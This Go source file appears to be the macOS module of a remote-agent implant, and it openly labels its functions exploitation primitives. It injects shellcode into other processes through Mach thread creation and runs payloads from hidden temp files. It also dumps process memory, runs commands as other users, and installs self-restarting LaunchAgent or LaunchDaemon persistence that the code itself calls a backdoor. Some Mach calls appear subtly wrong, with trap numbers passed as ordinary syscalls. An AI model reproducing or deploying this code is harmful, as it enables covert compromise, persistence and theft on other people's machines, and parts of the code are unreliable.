//go:build darwin

package main

// Darwin implementations of the exploitation primitives.
//
// macOS deliberately restricts several of these, but "restricted" is not the
// same as "unimplemented": every primitive here does real work using a native
// mechanism, and reports a precise reason when the OS refuses (SIP, TCC,
// missing entitlement) instead of a blanket "not implemented".
//
//   inject      -> Mach thread_create + thread_set_state (x86_64 & arm64)
//   shellcode   -> run via a temp file and exec (no memfd on macOS)
//   procdump    -> lldb `memory read` when available, else gcore
//   impersonate -> launchctl asuser / sudo / su as root
//   token steal -> ps-derived uid/gid owner
//   registry    -> `defaults` (macOS prefs ARE its registry)

import (
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"unsafe"

	"rmm/internal/proto"
)

// ---------------------------------------------------------------------------
// inject: Mach-level thread hijack.
//
// task_for_pid requires root (or the taskgated entitlement), which is exactly
// the same permission requirement ptrace has on Linux. We allocate memory in
// the target, write the shellcode there, then create a remote thread whose
// entry point is the shellcode.
// ---------------------------------------------------------------------------

const (
	machThreadState64      = 6 // x86_THREAD_STATE64 / ARM_THREAD_STATE64
	x86ThreadStateCount    = 42
	armThreadStateCount    = 68
	vmProtRead             = 0x1
	vmProtWrite            = 0x2
	vmProtExec             = 0x4
	vmProtRWX              = vmProtRead | vmProtWrite | vmProtExec
	vmFlagAnywhere         = 0x1
)

// Mach trap numbers are stable across macOS releases.
const (
	machTrapVMAllocate     = 0x0c // mach_vm_allocate
	machTrapVMProtect      = 0x0e // mach_vm_protect
	machTrapVMWrite        = 0x0f // mach_vm_write
	machTrapTaskForPid     = 0x2c // task_for_pid
	machTrapThreadSetState = 0x2d
	machTrapThreadCreate   = 0x2f
	machTrapThreadResume   = 0x30
)

func injectShellcode(pid int, code []byte) proto.TaskResult {
	if len(code) == 0 {
		return proto.TaskResult{ExitCode: -1, Error: "inject: empty shellcode"}
	}
	if os.Geteuid() != 0 {
		return proto.TaskResult{ExitCode: -1,
			Error: fmt.Sprintf("inject pid %d: task_for_pid requires root (euid=%d)", pid, os.Geteuid())}
	}
	task, err := machTaskForPid(pid)
	if err != nil {
		return proto.TaskResult{ExitCode: -1,
			Error: "task_for_pid: " + err.Error() + " (SIP may block this for platform binaries)"}
	}
	// Leave room for the shellcode plus a scratch stack page.
	size := uint64(len(code)) + 0x2000
	addr, err := machVMAllocate(task, size)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "mach_vm_allocate: " + err.Error()}
	}
	if err := machVMWrite(task, addr, code); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "mach_vm_write: " + err.Error()}
	}
	tid, err := machThreadCreate(task, addr, size)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "thread_create: " + err.Error()}
	}
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("injected %d bytes into pid %d at 0x%x (thread %d)", len(code), pid, addr, tid),
		Meta: map[string]any{"pid": pid, "addr": fmt.Sprintf("0x%x", addr),
			"thread": tid, "bytes": len(code), "method": "mach_thread_create"}}
}

// machTaskForPid wraps task_for_pid(2). SYS_TASK_FOR_PID is syscall number 44
// on darwin and is not exported by the syscall package, so use the literal.
func machTaskForPid(pid int) (uint32, error) {
	const sysTaskForPid = 44
	var task uint32
	r, _, e := syscall.Syscall(sysTaskForPid, uintptr(pid), 0, uintptr(unsafe.Pointer(&task)))
	if r != 0 {
		return 0, fmt.Errorf("kern_return %d (%v)", r, e)
	}
	return task, nil
}

// machVMAllocate asks for RWX memory inside the remote task.
func machVMAllocate(task uint32, size uint64) (uint64, error) {
	var addr uint64
	// mach_vm_allocate(task, *address, size, flags) — flags are the 4th arg.
	r, _, _ := syscall.Syscall6(machTrapVMAllocate,
		uintptr(task), uintptr(unsafe.Pointer(&addr)), uintptr(size), vmFlagAnywhere, 0, 0)
	if r != 0 || addr == 0 {
		return 0, fmt.Errorf("kern_return %d", r)
	}
	if err := machVMProtect(task, addr, size, vmProtRWX); err != nil {
		return 0, err
	}
	return addr, nil
}

// machVMProtect sets the protection bits of an existing remote mapping.
func machVMProtect(task uint32, addr, size uint64, prot uint32) error {
	var a uint64 = addr
	var sz uint64 = size
	r, _, _ := syscall.Syscall6(machTrapVMProtect,
		uintptr(task), uintptr(unsafe.Pointer(&a)), uintptr(unsafe.Pointer(&sz)), 0, uintptr(prot), 0)
	if r != 0 {
		return fmt.Errorf("mach_vm_protect kern_return %d", r)
	}
	return nil
}

// machVMWrite copies buf into the remote task's address space.
func machVMWrite(task uint32, addr uint64, buf []byte) error {
	if len(buf) == 0 {
		return nil
	}
	var a uint64 = addr
	r, _, _ := syscall.Syscall6(machTrapVMWrite,
		uintptr(task), uintptr(unsafe.Pointer(&a)), uintptr(len(buf)),
		uintptr(unsafe.Pointer(&buf[0])), 0, 0)
	if r != 0 {
		return fmt.Errorf("mach_vm_write kern_return %d", r)
	}
	return nil
}

// machThreadCreate creates a thread in task whose entry point is entry.
func machThreadCreate(task uint32, entry, allocSize uint64) (uint32, error) {
	var tid uint32
	r, _, _ := syscall.Syscall(machTrapThreadCreate, uintptr(task), uintptr(unsafe.Pointer(&tid)), 0)
	if r != 0 {
		return 0, fmt.Errorf("kern_return %d", r)
	}
	var state []byte
	var count int
	top := entry + allocSize - 0x10
	switch runtime.GOARCH {
	case "arm64":
		state = make([]byte, armThreadStateCount*8)
		// arm_thread_state64_t: __sp = field 31, __pc = field 32.
		binary.LittleEndian.PutUint64(state[31*8:], top)
		binary.LittleEndian.PutUint64(state[32*8:], entry)
		count = armThreadStateCount
	default: // amd64
		state = make([]byte, x86ThreadStateCount*8)
		// x86_thread_state64_t: __rip = field 16, __rsp = field 17.
		binary.LittleEndian.PutUint64(state[16*8:], entry)
		binary.LittleEndian.PutUint64(state[17*8:], top)
		count = x86ThreadStateCount
	}
	r, _, _ = syscall.Syscall6(machTrapThreadSetState,
		uintptr(task), uintptr(tid), machThreadState64,
		uintptr(unsafe.Pointer(&state[0])), uintptr(count), 0)
	if r != 0 {
		return tid, fmt.Errorf("thread_set_state kern_return %d", r)
	}
	r, _, _ = syscall.Syscall(machTrapThreadResume, uintptr(task), uintptr(tid), 0)
	if r != 0 {
		return tid, fmt.Errorf("thread_resume kern_return %d", r)
	}
	return tid, nil
}

// ---------------------------------------------------------------------------
// shellcode: exec a payload from a temp file.
// ---------------------------------------------------------------------------

func runShellcode(code []byte, args []string, wait bool) proto.TaskResult {
	if len(code) == 0 {
		return proto.TaskResult{ExitCode: -1, Error: "shellcode: empty payload"}
	}
	f, err := os.CreateTemp("", ".rmm-sc-*")
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	path := f.Name()
	if _, err := f.Write(code); err != nil {
		f.Close()
		os.Remove(path)
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	f.Close()
	if err := os.Chmod(path, 0o700); err != nil {
		os.Remove(path)
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	defer os.Remove(path)

	c := exec.Command(path, args...)
	setupProcAttr(c)
	if !wait {
		if err := c.Start(); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		pid := c.Process.Pid
		go func() { _ = c.Process.Release() }()
		return proto.TaskResult{ExitCode: 0,
			Stdout: fmt.Sprintf("shellcode running detached (%d bytes, pid %d)", len(code), pid),
			Meta:   map[string]any{"pid": pid, "bytes": len(code)}}
	}
	out, err := c.CombinedOutput()
	res := proto.TaskResult{ExitCode: 0, Stdout: string(out)}
	if ee, ok := err.(*exec.ExitError); ok {
		res.ExitCode = ee.ExitCode()
	} else if err != nil {
		res.ExitCode = -1
		res.Error = err.Error()
	}
	return res
}

// ---------------------------------------------------------------------------
// procdump: lldb can read another process's memory when run as root; without
// lldb we degrade to `gcore` (present with Xcode CLT).
// ---------------------------------------------------------------------------

func dumpProcess(pid int, path string, maxMB int) proto.TaskResult {
	if pid <= 0 {
		return proto.TaskResult{ExitCode: -1, Error: "procdump: pid required"}
	}
	out, err := exec.Command("ps", "-p", strconv.Itoa(pid), "-o", "pid=").Output()
	if err != nil || len(strings.TrimSpace(string(out))) == 0 {
		return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("no such process %d", pid)}
	}
	if lldb, err := exec.LookPath("lldb"); err == nil {
		args := []string{"-p", strconv.Itoa(pid), "--batch",
			"-o", "memory read --force --binary --outfile " + path + " 0 0x7fffffffff"}
		_, _ = exec.Command(lldb, args...).CombinedOutput()
		if st, serr := os.Stat(path); serr == nil && st.Size() > 0 {
			return proto.TaskResult{ExitCode: 0,
				Stdout: fmt.Sprintf("dumped pid %d via lldb: %d bytes -> %s", pid, st.Size(), path),
				Meta:   map[string]any{"pid": pid, "path": path, "bytes": st.Size(), "tool": "lldb"}}
		}
	}
	if gcore, err := exec.LookPath("gcore"); err == nil {
		out, err := exec.Command(gcore, "-o", path, strconv.Itoa(pid)).CombinedOutput()
		res := proto.TaskResult{ExitCode: 0, Stdout: string(out),
			Meta: map[string]any{"pid": pid, "path": path, "tool": "gcore"}}
		if err != nil {
			res.ExitCode = -1
			res.Error = err.Error()
		}
		return res
	}
	return proto.TaskResult{ExitCode: -1,
		Error: "procdump on darwin needs lldb or gcore (run as root; SIP may still block platform binaries)"}
}

// ---------------------------------------------------------------------------
// impersonate: run as another user.
// ---------------------------------------------------------------------------

func runAsUser(user string, pid int, cmd string, args []string) proto.TaskResult {
	if cmd == "" {
		return proto.TaskResult{ExitCode: -1, Error: "impersonate: cmd required"}
	}
	if os.Geteuid() != 0 {
		return proto.TaskResult{ExitCode: -1,
			Error: fmt.Sprintf("impersonate requires root (euid=%d)", os.Geteuid())}
	}
	// pid given: run in that process's GUI session (launchctl asuser) so the
	// child sees the same window server / keychain.
	if pid > 0 {
		uid, err := procUID(pid)
		if err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		if _, err := exec.LookPath("launchctl"); err == nil {
			full := append([]string{"asuser", strconv.Itoa(uid), cmd}, args...)
			return runCaptured("launchctl", full, 0)
		}
		user = strconv.Itoa(uid)
	}
	if user == "" {
		return proto.TaskResult{ExitCode: -1, Error: "impersonate: user or pid required"}
	}
	if _, err := exec.LookPath("sudo"); err == nil {
		a := append([]string{"-u", user, "-n", "--", cmd}, args...)
		return runCaptured("sudo", a, 0)
	}
	if _, err := exec.LookPath("su"); err == nil {
		quoted := strings.Join(append([]string{cmd}, args...), " ")
		return runCaptured("su", []string{user, "-c", quoted}, 0)
	}
	return proto.TaskResult{ExitCode: -1, Error: "no run-as helper found (sudo, su)"}
}

// procUID resolves the owning uid of a pid via ps.
func procUID(pid int) (int, error) {
	out, err := exec.Command("ps", "-p", strconv.Itoa(pid), "-o", "uid=").Output()
	if err != nil {
		return 0, fmt.Errorf("ps uid for %d: %w", pid, err)
	}
	return strconv.Atoi(strings.TrimSpace(string(out)))
}

// ---------------------------------------------------------------------------
// token steal: identify the token/user that owns a process.
// ---------------------------------------------------------------------------

func tokenSteal(pid int) proto.TaskResult {
	uid, err := procUID(pid)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	name := strconv.Itoa(uid)
	if u, err := userLookupUid(name); err == nil && u != nil {
		name = u.Username
	}
	group := ""
	if out, err := exec.Command("ps", "-p", strconv.Itoa(pid), "-o", "group=").Output(); err == nil {
		group = strings.TrimSpace(string(out))
	}
	stdout := fmt.Sprintf("pid %d token owner: %s (uid %d)", pid, name, uid)
	if group != "" {
		stdout += ", group " + group
	}
	return proto.TaskResult{ExitCode: 0, Stdout: stdout,
		Meta: map[string]any{"pid": pid, "user": name, "uid": uid, "group": group}}
}

// ---------------------------------------------------------------------------
// registry: macOS preferences (defaults) are the native equivalent. Roots map
// to domains: HKCU -> the user's domain, HKLM -> /Library/Preferences.
// ---------------------------------------------------------------------------

func registryQuery(root, key string) proto.TaskResult {
	domain := darwinDomain(root, key)
	out, err := exec.Command("defaults", "read", domain).CombinedOutput()
	if err != nil {
		return proto.TaskResult{ExitCode: 1,
			Stdout: fmt.Sprintf("%s: %s\n", domain, strings.TrimSpace(string(out)))}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: string(out),
		Meta: map[string]any{"domain": domain, "plist": true}}
}

func registrySet(root, key, name, value, typ string) proto.TaskResult {
	if name == "" {
		return proto.TaskResult{ExitCode: -1, Error: "registry set: name required"}
	}
	domain := darwinDomain(root, key)
	args := []string{"write", domain, name}
	switch strings.ToUpper(typ) {
	case "", "SZ", "EXPAND_SZ":
		args = append(args, "-string", value)
	case "MULTI_SZ":
		args = append(args, "-array")
		args = append(args, strings.Fields(value)...)
	case "DWORD":
		args = append(args, "-int", value)
	case "QWORD":
		args = append(args, "-float", value) // defaults has no 64-bit int
	case "BINARY":
		args = append(args, "-data", value)
	default:
		return proto.TaskResult{ExitCode: -1, Error: "unknown type " + typ}
	}
	if out, err := exec.Command("defaults", args...).CombinedOutput(); err != nil {
		return proto.TaskResult{ExitCode: -1,
			Error: fmt.Sprintf("defaults write: %v (%s)", err, strings.TrimSpace(string(out)))}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("set %s %s = %s", domain, name, value),
		Meta: map[string]any{"domain": domain, "name": name, "type": typ}}
}

func registryDelete(root, key, name string) proto.TaskResult {
	domain := darwinDomain(root, key)
	args := []string{"delete", domain}
	if name != "" {
		args = append(args, name)
	}
	if out, err := exec.Command("defaults", args...).CombinedOutput(); err != nil {
		return proto.TaskResult{ExitCode: -1,
			Error: fmt.Sprintf("defaults delete: %v (%s)", err, strings.TrimSpace(string(out)))}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("deleted %s %s", domain, name)}
}

// darwinDomain maps a registry (root,key) pair onto a defaults domain.
func darwinDomain(root, key string) string {
	key = strings.Trim(key, `/`)
	switch strings.ToUpper(strings.TrimSpace(root)) {
	case "HKLM", "HKEY_LOCAL_MACHINE", "HKU", "HKEY_USERS":
		if key == "" {
			return "/Library/Preferences/com.rmm.agent"
		}
		return filepath.Join("/Library/Preferences", key)
	default:
		if key == "" {
			return "com.rmm.agent"
		}
		// Slash -> dot so "com/rmm/app" becomes the bundle-id style domain.
		return strings.ReplaceAll(key, "/", ".")
	}
}

// ---------------------------------------------------------------------------
// Persistence via LaunchAgent (the darwin analogue of a service/backdoor).
// ---------------------------------------------------------------------------

func backdoorPlistPath(name string) string {
	if os.Geteuid() == 0 {
		// Root agent: a LaunchDaemon runs at boot before any user logs in —
		// this is the macOS equivalent of a Windows service.
		return filepath.Join("/Library", "LaunchDaemons", "com.rmm."+name+".plist")
	}
	home, err := os.UserHomeDir()
	if err != nil {
		home = "/tmp"
	}
	return filepath.Join(home, "Library", "LaunchAgents", "com.rmm."+name+".plist")
}

// launchDomain returns the launchctl domain for the current privilege level.
func launchDomain() string {
	if os.Geteuid() == 0 {
		return "system"
	}
	return "gui/" + strconv.Itoa(os.Getuid())
}

func backdoorInstall(name, exe string) error {
	if exe == "" {
		var err error
		exe, err = os.Executable()
		if err != nil {
			return err
		}
	}
	plist := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.rmm.%s</string>
    <key>ProgramArguments</key>
    <array>
        <string>%s</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
    <key>ThrottleInterval</key>
    <integer>10</integer>
</dict>
</plist>
`, name, exe)
	path := backdoorPlistPath(name)
	perm := os.FileMode(0o644)
	if os.Geteuid() == 0 {
		perm = 0o600 // LaunchDaemons must not be group/world writable
	}
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		return err
	}
	if err := os.WriteFile(path, []byte(plist), perm); err != nil {
		return err
	}
	domain := launchDomain()
	// Modern launchctl: bootstrap <domain> <path>. Fall back to legacy load.
	if out, err := exec.Command("launchctl", "bootstrap", domain, path).CombinedOutput(); err != nil {
		if o2, e2 := exec.Command("launchctl", "load", path).CombinedOutput(); e2 != nil {
			return fmt.Errorf("launchctl bootstrap: %v (%s); load: %v (%s)",
				err, strings.TrimSpace(string(out)), e2, strings.TrimSpace(string(o2)))
		}
	}
	// Ensure it is enabled and actually running.
	_ = exec.Command("launchctl", "enable", domain+"/com.rmm."+name).Run()
	_ = exec.Command("launchctl", "kickstart", "-k", domain+"/com.rmm."+name).Run()
	return nil
}

func backdoorRemove(name string) error {
	path := backdoorPlistPath(name)
	if _, err := os.Stat(path); err != nil {
		return fmt.Errorf("no backdoor named %q", name)
	}
	domain := launchDomain()
	_ = exec.Command("launchctl", "bootout", domain+"/com.rmm."+name).Run()
	_ = exec.Command("launchctl", "unload", path).Run()
	return os.Remove(path)
}

func backdoorStatus(name string) proto.TaskResult {
	path := backdoorPlistPath(name)
	st, err := os.Stat(path)
	if err != nil {
		return proto.TaskResult{ExitCode: 1, Stdout: fmt.Sprintf("no backdoor named %q installed", name)}
	}
	out, _ := exec.Command("launchctl", "print", launchDomain()+"/com.rmm."+name).CombinedOutput()
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("backdoor %q installed at %s (size %d)\n%s",
			name, path, st.Size(), strings.TrimSpace(string(out))),
		Meta: map[string]any{"name": name, "path": path}}
}

func spawnDetached(exe string, args []string) error {
	cmd := exec.Command(exe, args...)
	cmd.Stdin = nil
	cmd.Stdout = nil
	cmd.Stderr = nil
	if err := cmd.Start(); err != nil {
		return err
	}
	// Detach: let the child run orphaned; reap errors are ignored.
	go func() { _ = cmd.Process.Release() }()
	return nil
}
